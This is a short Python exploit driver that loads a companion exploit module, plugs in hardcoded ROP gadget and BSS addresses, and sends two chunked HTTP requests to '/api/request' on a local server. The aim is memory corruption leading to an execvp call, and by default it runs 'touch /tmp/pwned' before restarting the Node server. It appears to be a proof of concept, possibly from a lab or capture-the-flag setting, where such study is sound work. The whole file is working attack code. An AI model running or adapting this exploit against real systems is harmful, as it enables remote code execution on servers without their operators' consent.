#!/usr/bin/env python3
import sys, os, time, socket, types
port=int(os.environ.get('PORT','3000'))
staged=int(sys.argv[1],0) if len(sys.argv)>1 else 0x12FEC748
cmd=(sys.argv[2] if len(sys.argv)>2 else 'touch /tmp/pwned; exec node /app/server.js').encode()
mod=types.ModuleType('ex')
exec(open(os.path.join(os.path.dirname(__file__),'eqst_exploit.py')).read().replace('if __name__=="__main__": raise SystemExit(main())',''), mod.__dict__)
mod.GADGET={"mov_rax_rdi":0xeaf440,"pivot":0x228f8b8,"pop_rax":0xe81d9b,"pop_rdx":0xeebde2,"write":0xec29ee,"sub_rax_rdx":0x1495d5d,"push_rbp":0x1f8fe52,"leave":0xe3e8c6,"pop_rdi":0x1201233,"pop_rsi":0xf9522e,"execvp":0xe37d00}
mod.BSS={"bash":0x6b72800,"cc":0x6b73800,"cmd":0x6b73000,"argv":0x6b74000}
mod.STAGED_POS=staged
prefix=mod.build_rop_prefix(cmd+b'\0')
first=mod.build_request1(prefix); second=mod.build_request2(); hdr=mod.http_header('/api/request')
s=socket.create_connection(('127.0.0.1',port),10)
s.sendall(hdr+mod._chunk(first)); time.sleep(0.4)
s.sendall(mod._chunk(second)+b'0\r\n\r\n')
try:
    s.settimeout(2); print('resp',s.recv(200))
except Exception as e: print('recv err',repr(e))
s.close()
